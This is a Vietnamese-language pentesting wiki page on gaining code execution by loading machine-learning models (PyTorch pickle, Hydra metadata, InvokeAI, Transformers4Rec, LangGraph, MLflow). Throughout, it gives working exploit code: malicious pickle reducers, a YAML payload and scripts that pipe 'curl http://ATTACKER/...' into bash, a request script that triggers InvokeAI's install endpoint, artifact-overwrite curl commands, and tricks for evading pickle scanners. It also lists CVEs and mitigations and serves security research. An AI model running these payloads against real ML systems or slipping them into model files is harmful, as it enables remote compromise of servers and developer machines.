# <span class="translation-source-anchor" id="models-rce"></span>Mô hình RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Tải mô hình lên RCE

Các mô hình học máy thường được chia sẻ ở nhiều định dạng khác nhau, chẳng hạn như ONNX, TensorFlow, PyTorch, v.v. Các mô hình này có thể được tải vào máy của nhà phát triển hoặc hệ thống sản xuất để sử dụng. Thông thường, các mô hình không nên chứa mã độc, nhưng có một số trường hợp mô hình có thể được dùng để thực thi mã tùy ý trên hệ thống như một tính năng có chủ đích hoặc do lỗ hổng trong thư viện tải mô hình.

Bảng sau liệt kê các lỗ hổng tiêu biểu trong nhóm này:

| **Khung / Công cụ**        | **Lỗ hổng (CVE nếu có)**                                                    | **Phương thức RCE**                                                                                                                           | **Tài liệu tham khảo**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Giải tuần tự hóa không an toàn trong* `torch.load` **(CVE-2025-32434)**                                                              | Pickle độc hại trong điểm kiểm tra mô hình dẫn đến thực thi mã (vượt qua biện pháp bảo vệ `weights_only`)                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF + tải mô hình độc hại gây thực thi mã; RCE do giải tuần tự hóa Java trong API quản lý                                        | |
| **NVIDIA Merlin Transformers4Rec** | Giải tuần tự hóa điểm kiểm tra không an toàn thông qua `torch.load` **(CVE-2025-23298)**                                           | Điểm kiểm tra không đáng tin cậy kích hoạt bộ rút gọn pickle trong quá trình `load_model_trainer_states_from_checkpoint` → thực thi mã trong tiến trình ML            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (trình quản lý điểm kiểm tra SQLite/Redis) | SQLi + hook mở rộng MessagePack không an toàn **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | Khóa `filter` do người dùng kiểm soát chèn cú pháp SQL/đường dẫn JSON, `UNION SELECT` tạo giả một hàng điểm kiểm tra, sau đó quá trình giải tuần tự hóa `msgpack` nhập và gọi mã Python do kẻ tấn công chọn | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (YAML không an toàn) <br> **CVE-2024-3660** (lớp Lambda của Keras)                                                      | Tải mô hình từ YAML sử dụng `yaml.unsafe_load` (thực thi mã) <br> Tải mô hình có lớp **Lambda** sẽ chạy mã Python tùy ý          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (phân tích cú pháp TFLite)                                                                                          | Mô hình `.tflite` được tạo thủ công gây tràn số nguyên → hỏng vùng nhớ heap (có khả năng thực thi mã từ xa)                                                      | |
| **Scikit-learn** (Python)   | **CVE-2020-13092** (joblib/pickle)                                                                                           | Tải mô hình bằng `joblib.load` sẽ thực thi pickle chứa mã khai thác `__reduce__` của kẻ tấn công                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (`np.load` không an toàn) *bị tranh cãi*                                                                              | Mặc định, `numpy.load` cho phép mảng đối tượng được pickle – tệp `.npy/.npz` độc hại kích hoạt thực thi mã                                            | |
| **ONNX / ONNX Runtime**     | **CVE-2022-25882** (duyệt đường dẫn) <br> **CVE-2024-5187** (duyệt đường dẫn trong tar)                                                    | Đường dẫn đến trọng số bên ngoài của mô hình ONNX có thể thoát khỏi thư mục (đọc tệp tùy ý) <br> Tệp tar chứa mô hình ONNX độc hại có thể ghi đè tệp tùy ý (dẫn đến thực thi mã từ xa) | |
| ONNX Runtime (rủi ro thiết kế)  | *(Không có CVE)* toán tử tùy chỉnh / luồng điều khiển ONNX                                                                                    | Mô hình có toán tử tùy chỉnh yêu cầu tải mã gốc của kẻ tấn công; đồ thị mô hình phức tạp có thể lợi dụng logic để thực hiện các phép tính ngoài ý muốn   | |
| **NVIDIA Triton Server**    | **CVE-2023-31036** (duyệt đường dẫn)                                                                                          | Sử dụng API tải mô hình khi bật `--model-control` cho phép duyệt đường dẫn tương đối để ghi tệp (ví dụ: ghi đè `.bashrc` nhằm thực thi mã từ xa)    | |
| **GGML (định dạng GGUF)**      | **CVE-2024-25664 … 25668** (nhiều lỗi tràn vùng nhớ heap)                                                                         | Tệp mô hình GGUF sai định dạng gây tràn bộ đệm heap trong trình phân tích cú pháp, cho phép thực thi mã tùy ý trên hệ thống nạn nhân                     | |
| **Keras (định dạng cũ)**   | *(Không có CVE mới)* Mô hình Keras H5 cũ                                                                                         | Mô hình HDF5 (`.h5`) độc hại có mã trong lớp Lambda vẫn thực thi khi tải (safe_mode của Keras không áp dụng cho định dạng cũ – “tấn công hạ cấp”) | |
| **Các loại khác** (chung)        | *Lỗi thiết kế* – Tuần tự hóa Pickle                                                                                         | Nhiều công cụ ML (ví dụ: định dạng mô hình dựa trên pickle, Python `pickle.load`) sẽ thực thi mã tùy ý được nhúng trong tệp mô hình nếu không có biện pháp giảm thiểu | |
| **NeMo / uni2TS / FlexTok (Hydra)** | Siêu dữ liệu không đáng tin cậy được truyền vào `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Siêu dữ liệu/cấu hình mô hình do kẻ tấn công kiểm soát đặt `_target_` thành một hàm gọi bất kỳ (ví dụ: `builtins.exec`) → được thực thi trong khi tải, ngay cả với các định dạng “an toàn” (`.safetensors`, `.nemo`, `config.json` của kho lưu trữ) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Ngoài ra, có một số mô hình dựa trên Python pickle, chẳng hạn như các mô hình được [PyTorch](https://github.com/pytorch/pytorch/security) sử dụng, có thể được dùng để thực thi mã tùy ý trên hệ thống nếu không được tải bằng `weights_only=True`. Vì vậy, bất kỳ mô hình nào dựa trên pickle đều có thể đặc biệt dễ bị kiểu tấn công này, ngay cả khi chúng không được liệt kê trong bảng trên.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Lách các bước kiểm tra tĩnh đối với checkpoint dựa trên pickle

Một quy trình tải mô hình gọi `pickle.load()`, `joblib.load()` hoặc `torch.load(..., weights_only=False)` không hạn chế là một điểm thực thi, chứ không đơn thuần là bộ phân tích cú pháp.<sup>[[22]](#references)</sup> Trong PyTorch 2.6, `torch.load()` mặc định là `weights_only=True` khi không cung cấp mô-đun pickle tùy chỉnh; các ví dụ dưới đây yêu cầu một trình tải không hạn chế hoặc một ứng dụng vô hiệu hóa biện pháp bảo vệ này để tải đối tượng không được hỗ trợ.<sup>[[4]](#references)</sup> Kết quả quét tĩnh sạch không làm thay đổi ranh giới đó.<sup>[[21]](#references)</sup>

Xem [Giải tuần tự hóa Python pickle](../pentesting-web/deserialization/#pickle) để biết nguyên thủy `__reduce__` cơ bản và [Danh sách cho phép nhập ML của Fickling](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) để biết các bước kiểm tra nhập trong thời gian chạy.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Đăng ký một hàm gọi, sau đó phân giải nó bằng `EXT2`

Một pickle có thể gọi `copyreg.add_extension` thông qua `REDUCE`, đăng ký một cặp mô-đun/tên với mã phần mở rộng dạng số do kẻ tấn công chọn. Một `EXT2` xuất hiện sau đó sẽ phân giải mã đó thành hàm gọi, rồi một `REDUCE` khác có thể gọi hàm này. Vì vậy, hàm gọi quan trọng không phải là toán hạng của opcode `GLOBAL` hoặc `STACK_GLOBAL`. Binarly đã minh họa điều này bằng `multiprocessing.util.spawnv_passfds`; bốn trong số năm trình quét được đánh giá đã bỏ sót, trong khi SaferPickle phát hiện ra. Việc thay đổi sổ đăng ký và phân giải `EXT2` diễn ra bên trong cùng một thao tác giải tuần tự hóa.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Đây là sơ đồ opcode, không phải checkpoint hoàn chỉnh: trình tải bên ngoài phải chấp nhận luồng pickle bao quanh. Một trình quét chỉ tìm các toán hạng `GLOBAL` nguy hiểm sẽ bỏ sót lần tra cứu về sau; trình quét không hỗ trợ `EXT2` có thể thất bại trước khi đưa ra kết luận. Ngay cả danh sách cho phép nghiêm ngặt cũng có thể từ chối chính `copyreg.add_extension`.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Che giấu các kiểu đối tượng mã được tạo ra bên trong những hàm thông thường

Một chuỗi pickle khác có thể lấy `FunctionType` từ `type(copy.copy)` và `CodeType` từ `type(copy.copy.__code__)`, sau đó tạo một đối tượng mã từ bytecode được cung cấp, bọc nó thành một hàm rồi gọi hàm đó. Biến thể được công bố lấy `__code__` thông qua `operator.methodcaller('__getattribute__', '__code__')`, nên pickle không cần nhập bất kỳ hàm tạo nào trong hai hàm đó theo tên. Bố cục trường `CodeType(...)` và bytecode của nó phụ thuộc vào phiên bản CPython; payload được tạo cho một trình thông dịch khác có thể thất bại trước khi thực thi. SaferPickle vẫn đánh dấu mẫu minh họa là đáng ngờ, nhưng hạ mức độ xuống `suspicious`; bốn trình quét còn lại trong số được đánh giá đã bỏ sót mẫu đó.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Kích hoạt lần tải mô hình thứ hai từ một đối số pickle

Một pickle bên ngoài có thể gọi `torch.storage._load_from_bytes` với một mô hình đã tuần tự hóa do kẻ tấn công cung cấp làm đối số. Hàm đó gọi `torch.load(io.BytesIO(b), weights_only=False)`, vì vậy mô hình lồng bên trong được giải tuần tự mà không có giới hạn chỉ tải trọng số, dù với trình quét opcode cấp cao nhất, nó chỉ giống như các byte được truyền cho một hàm gọi. Lần tải bên ngoài vẫn phải cho phép hàm gọi đó; `weights_only=True` không tự động khiến pickle bên ngoài chấp nhận nó. Các trình quét không đệ quy vào những byte lồng bên trong có thể bỏ sót chuỗi `GLOBAL`/`REDUCE` bên trong.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Phân giải tên mô-đun pickle cũ tại thời điểm tải

Với các giao thức pickle thấp hơn 3, mặc định `fix_imports=True` của Python ánh xạ tham chiếu `GLOBAL` tới `commands.run` thành `subprocess.run` thông qua `_compat_pickle.IMPORT_MAPPING`. Vì vậy, trình quét so sánh chuỗi mô-đun nguyên văn với danh sách cấm `subprocess` có thể bỏ sót hàm gọi lúc chạy. Điều này đòi hỏi bộ tải giữ nguyên ánh xạ tương thích và chấp nhận các đối số gọi tương ứng.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Đưa checkpoint không phải ZIP vượt qua trình quét chỉ dành cho ZIP

Việc chọn định dạng có thể thất bại độc lập với việc kiểm tra opcode: Binarly phát hiện ModelScan 0.8.8 chuyển các tệp `.bin`, `.pt`, `.pth` và `.ckpt` đến trình quét PyTorch chuyên xử lý ZIP, rồi bỏ qua luồng pickle không phải ZIP thay vì chuyển sang trình quét pickle thông thường. Báo cáo này cũng ghi nhận một bố cục mô hình TAR cũ mà `torch.load()` chấp nhận, nhưng ModelScan và JFrog không kiểm tra. Đây là những lỗ hổng phụ thuộc vào phiên bản trình quét, không phải đặc tính của mọi trình quét mô hình.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Thực thi trước khi trình phân tích tĩnh xử lý đến phần đuôi không hợp lệ

Trình quét duyệt toàn bộ pickle bằng `pickletools.genops()` có thể phát sinh lỗi khi gặp opcode bị cắt cụt sau một `REDUCE` hợp lệ. Unpickler không bị hạn chế đã gọi hàm đó trước khi gặp phần đuôi, ngay cả khi toàn bộ quá trình tải về sau phát sinh ngoại lệ. Mẫu được báo cáo đặt một `BINUNICODE` bị cắt cụt ngay sau `REDUCE` thực thi, khiến `pickletools.genops()` thất bại trong khi tác động phụ ghi tệp trước đó đã xảy ra. Cách này chỉ qua mặt được trình quét nếu trình quét coi lỗi phân tích cú pháp là sạch hoặc bỏ qua tệp. Cách này chỉ hữu ích khi tác dụng phụ xảy ra mà không cần trả về mô hình thành công; mục tiêu yêu cầu tải hoàn tất có thể từ chối tạo tác.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>RCE qua siêu dữ liệu Hydra (vẫn hoạt động với safetensors)

`hydra.utils.instantiate()` nhập và gọi mọi `_target_` dạng đường dẫn chấm trong đối tượng cấu hình/siêu dữ liệu. Khi các thư viện như Hugging Face Transformers đưa **siêu dữ liệu mô hình không đáng tin cậy** vào `instantiate()`, kẻ tấn công có thể cung cấp một hàm có thể gọi cùng các đối số để thực thi ngay trong lúc tải mô hình (không cần pickle).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Ví dụ tải trọng (hoạt động trong `.nemo` `model_config.yaml`, `config.json` của kho lưu trữ hoặc `__metadata__` bên trong `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Các điểm chính:
- Được kích hoạt trước khi khởi tạo mô hình trong NeMo `restore_from/from_pretrained`, các bộ mã hóa Hugging Face của uni2TS và trình tải FlexTok.
- Danh sách chặn chuỗi của Hydra có thể bị qua mặt thông qua các đường dẫn nhập thay thế (ví dụ: `enum.bltns.eval`) hoặc tên được ứng dụng phân giải (ví dụ: `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- FlexTok cũng phân tích siêu dữ liệu dạng chuỗi bằng `ast.literal_eval`, cho phép gây DoS (làm CPU/bộ nhớ quá tải) trước khi gọi Hydra.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 RCE InvokeAI qua `torch.load` (CVE-2024-12029)

`InvokeAI` là giao diện web mã nguồn mở phổ biến cho Stable-Diffusion. Các phiên bản **5.3.1 – 5.4.2** cung cấp điểm cuối REST `/api/v2/models/install`, cho phép người dùng tải xuống và tải mô hình từ URL bất kỳ.<sup>[[1]](#references)</sup>

Bên trong, điểm cuối này cuối cùng gọi:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Khi tệp được cung cấp là **checkpoint PyTorch (`*.ckpt`)**, `torch.load` thực hiện **giải tuần tự hóa pickle**.  Vì nội dung đến trực tiếp từ URL do người dùng kiểm soát, kẻ tấn công có thể nhúng một đối tượng độc hại với phương thức `__reduce__` tùy chỉnh vào checkpoint; phương thức này được thực thi **trong quá trình giải tuần tự hóa**, dẫn đến **thực thi mã từ xa (RCE)** trên máy chủ InvokeAI.

Lỗ hổng được gán mã **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Hướng dẫn khai thác từng bước

1. Tạo checkpoint độc hại:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Lưu trữ `payload.ckpt` trên máy chủ HTTP do bạn kiểm soát (ví dụ: `http://ATTACKER/payload.ckpt`).
3. Kích hoạt điểm cuối dễ bị tấn công (không cần xác thực):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Khi InvokeAI tải tệp xuống, nó gọi `torch.load()` → gadget `os.system` chạy và kẻ tấn công chiếm được khả năng thực thi mã trong ngữ cảnh của tiến trình InvokeAI.

Khai thác có sẵn: mô-đun **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` tự động hóa toàn bộ quy trình.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Điều kiện

•  InvokeAI 5.3.1-5.4.2 (cờ scan mặc định **false**)
•  `/api/v2/models/install` có thể bị kẻ tấn công truy cập
•  Tiến trình có quyền thực thi lệnh shell

#### <span class="translation-source-anchor" id="mitigations"></span>Biện pháp giảm thiểu

* Nâng cấp lên **InvokeAI ≥ 5.4.3** – bản vá đặt `scan=True` làm mặc định và quét phần mềm độc hại trước khi giải tuần tự hóa.<sup>[[2]](#references)</sup>
* Đối với từ điển trạng thái tensor, hãy dùng API `torch.load(file, weights_only=True)` được tài liệu hóa.<sup>[[26]](#references)</sup> Cách này hạn chế việc giải tuần tự hóa bằng pickle nhưng không ngăn được tấn công từ chối dịch vụ.<sup>[[4]](#references)</sup>
* Áp dụng danh sách cho phép / chữ ký cho nguồn mô hình và chạy dịch vụ với quyền tối thiểu.

> ⚠️ Hãy nhớ rằng **bất kỳ** định dạng nào dựa trên Python pickle (bao gồm nhiều tệp `.pt`, `.pkl`, `.ckpt`, `.pth`) vốn không an toàn khi giải tuần tự hóa từ các nguồn không đáng tin cậy.

---

Với các phiên bản InvokeAI cũ hơn chạy sau proxy ngược, hãy thêm những quy tắc này vào vị trí proxy cài đặt mô hình hiện có. Nginx dừng ở quy tắc khớp đầu tiên, vì vậy danh sách cho phép CI phải đứng trước `deny all`; đảo thứ tự cũng sẽ chặn các máy khách CI.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 RCE trong NVIDIA Merlin Transformers4Rec do `torch.load` không an toàn (CVE-2025-23298)

Transformers4Rec của NVIDIA (thuộc Merlin) có bộ tải checkpoint không an toàn, gọi trực tiếp `torch.load()` trên các đường dẫn do người dùng cung cấp. Vì `torch.load` dựa vào Python `pickle`, checkpoint do kẻ tấn công kiểm soát có thể thực thi mã tùy ý thông qua một reducer trong quá trình giải tuần tự hóa.<sup>[[5]](#references)</sup>

Đường dẫn dễ bị tấn công (trước khi sửa): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Vì sao điều này dẫn đến RCE: Trong Python pickle, một đối tượng có thể định nghĩa reducer (`__reduce__`/`__setstate__`) trả về một hàm có thể gọi và các đối số. Hàm này được thực thi trong quá trình giải tuần tự hóa bằng pickle. Nếu checkpoint chứa đối tượng như vậy, nó sẽ chạy trước khi bất kỳ trọng số nào được sử dụng.

Ví dụ tối giản về checkpoint độc hại:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Các phương thức phát tán và phạm vi ảnh hưởng:
- Checkpoint/mô hình bị cài mã độc được chia sẻ qua kho mã, bucket hoặc kho đăng ký tạo phẩm
- Các quy trình tự động tiếp tục huấn luyện/triển khai tự tải checkpoint
- Mã được thực thi bên trong các worker huấn luyện/suy luận, thường với quyền cao (ví dụ: quyền root trong container)

Khắc phục: Bản commit [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) đã thay lệnh gọi trực tiếp `torch.load()` bằng bộ giải tuần tự hóa có giới hạn và danh sách cho phép, được triển khai trong `transformers4rec/utils/serialization.py`. Bộ tải mới xác thực kiểu/dữ liệu và ngăn các hàm có thể gọi tùy ý được gọi trong quá trình tải.<sup>[[7]](#references)</sup>

Hướng dẫn phòng vệ dành riêng cho checkpoint PyTorch:
- Không giải tuần tự hóa dữ liệu không đáng tin cậy bằng pickle. Khi có thể, hãy ưu tiên các định dạng không thể thực thi mã như [Safetensors](https://huggingface.co/docs/safetensors/index) hoặc ONNX.
- Nếu bắt buộc phải dùng tuần tự hóa PyTorch, hãy đảm bảo `weights_only=True` (được hỗ trợ trong các phiên bản PyTorch mới hơn) hoặc dùng bộ giải tuần tự hóa bằng pickle tùy chỉnh với danh sách cho phép, tương tự bản vá Transformers4Rec.<sup>[[4]](#references)</sup>
- Xác thực nguồn gốc/chữ ký của mô hình và cô lập môi trường giải tuần tự hóa (seccomp/AppArmor; người dùng không phải root; hệ thống tệp bị hạn chế và không có lưu lượng mạng đi ra).
- Theo dõi các tiến trình con bất thường được khởi chạy từ dịch vụ ML khi tải checkpoint; truy vết việc sử dụng `torch.load()`/`pickle`.

POC và tài liệu tham khảo về lỗ hổng/bản vá:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Loader dễ bị khai thác trước bản vá: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC checkpoint độc hại: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Loader sau bản vá: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Ví dụ – tạo mô hình PyTorch độc hại

- Tạo mô hình:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Tải mô hình:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Giải tuần tự hóa Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

FaceDetection-DSFD của Tencent cung cấp endpoint `resnet` giải tuần tự hóa dữ liệu do người dùng kiểm soát. ZDI xác nhận rằng kẻ tấn công từ xa có thể dụ nạn nhân tải một trang/tệp độc hại, khiến trang/tệp đó gửi một blob đã tuần tự hóa được tạo riêng đến endpoint này và kích hoạt giải tuần tự hóa với quyền `root`, dẫn đến hệ thống bị xâm nhập hoàn toàn.

Luồng khai thác tương tự kiểu lạm dụng pickle thường gặp:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Mọi gadget có thể được gọi trong quá trình giải tuần tự hóa (hàm tạo, `__setstate__`, callback của framework, v.v.) đều có thể bị vũ khí hóa theo cách tương tự, bất kể dữ liệu được truyền qua HTTP, WebSocket hay tệp được thả vào thư mục được theo dõi.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>SQLi trong checkpointer LangGraph → RCE qua MessagePack

Chuỗi tấn công này đáng chú ý vì kẻ tấn công **không cần tải lên tệp mô hình độc hại**. Thay vào đó, ứng dụng để lộ một **API lưu trạng thái của tác tử AI** (`get_state_history(..., filter=...)`) và đầu vào của người dùng được chuyển đến bộ tạo truy vấn của checkpointer.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. SQLi cấu trúc trong bộ lọc siêu dữ liệu

Một mẫu SQLite dễ bị tấn công trông như sau:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Giá trị được ràng buộc sau đó, nhưng `query_key` được nối vào **chuỗi đường dẫn JSON**, nên dấu `'` bên trong khóa từ điển sẽ thoát khỏi `'$.{query_key}'` và chèn SQL. Bài học tương tự áp dụng cho **đường dẫn JSON, định danh, toán tử, `LIMIT` và trường TTL**: placeholder chỉ bảo vệ giá trị, không bảo vệ cú pháp cấu trúc của truy vấn.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` có thể nhắm đến các điểm tiếp nhận dữ liệu phía sau, không chỉ đánh cắp dữ liệu

Truy vấn trả về `type` và các byte `checkpoint` đã tuần tự hóa, sau đó được sử dụng như sau:

```python
self.serde.loads_typed((type, checkpoint))
```

Điều đó có nghĩa là SQLi trong mệnh đề `WHERE` có thể chèn một **hàng kết quả giả**:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Nếu mã phía sau phân tích cú pháp, giải tuần tự hóa, ghi hoặc thực thi bất kỳ cột nào được chọn, hãy xác định các cột đó được đưa đến điểm tiếp nhận nào. Trong trường hợp này, hàng giả biến SQLi thành **giải tuần tự hóa do kẻ tấn công kiểm soát**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Hook mở rộng MessagePack không an toàn tương đương với gadget thực thi mã

Đường xử lý `msgpack` của LangGraph sử dụng một hook mở rộng tùy chỉnh để giải nén một bộ tuple lồng nhau và thực thi:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Vì vậy, một đối tượng mở rộng MessagePack mã hóa thứ gì đó tương đương với `("os", "system", "id > /tmp/pwned")` sẽ nhập `os`, phân giải `system` và chạy lệnh. Khi rà soát các framework AI, hãy kiểm tra **bộ giải mã MessagePack/JSON/pickle tùy chỉnh** để tìm các thao tác nhập động, phản chiếu hoặc điều phối tùy ý đến đối tượng có thể gọi.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Mẫu kiểm tra thực tế cho các framework tác tử

Rà soát mọi dữ liệu đầu vào do người dùng kiểm soát được đưa đến:
- các API liệt kê lịch sử trạng thái / bộ nhớ / phát lại / điểm kiểm tra
- các trình tạo bộ lọc có cấu trúc tạo ra SQL hoặc các đoạn truy vấn Redis
- các bộ giải tuần tự tùy chỉnh (`pickle`, `msgpack`, hook đối tượng `json`, constructor YAML)
- các luồng khôi phục tin cậy vào những hàng được trả về từ lớp lưu trữ dữ liệu

Chuỗi khai thác cụ thể này ảnh hưởng đến các triển khai LangGraph tự lưu trữ sử dụng checkpointer **SQLite** hoặc **Redis** khi người dùng không đáng tin cậy có thể kiểm soát `filter`. Các phiên bản đã vá được nêu trong thông báo là `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` và `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Ghi đè artifact MLflow PyFunc dẫn đến thực thi mã từ xa bằng pickle

Một MLflow PyFunc được tạo từ `PythonModel` có thể lưu đối tượng đã tuần tự hóa dưới dạng `python_model.pkl`. Siêu dữ liệu mô hình chỉ định `mlflow.pyfunc.model` làm trình tải, và phần triển khai của MLflow dùng tên tệp này cho mô hình Python đã lưu. Do đó, quyền ghi vào kho artifact có thể dẫn đến việc thực thi mã trong một ứng dụng khác tải mô hình về sau.<sup>[[17]](#references)[[18]](#references)</sup>

Chuỗi khai thác hiệu quả là **quyền ghi artifact → thay thế pickle → khiến ứng dụng suy luận tải lại nó**. Với thử nghiệm sử dụng thư mục gốc `mlflow-artifacts:/...` được proxy hóa, hãy liệt kê thử nghiệm, lần chạy và đường dẫn artifact của mô hình. Máy chủ theo dõi cung cấp `GET` và `PUT` trên `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Một reducer tối giản có thể thực thi lệnh ngay khi ứng dụng tiêu thụ giải tuần tự hóa artifact. Tạo payload bằng phiên bản Python được khai báo trong `MLmodel` giúp tránh vấn đề tương thích.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

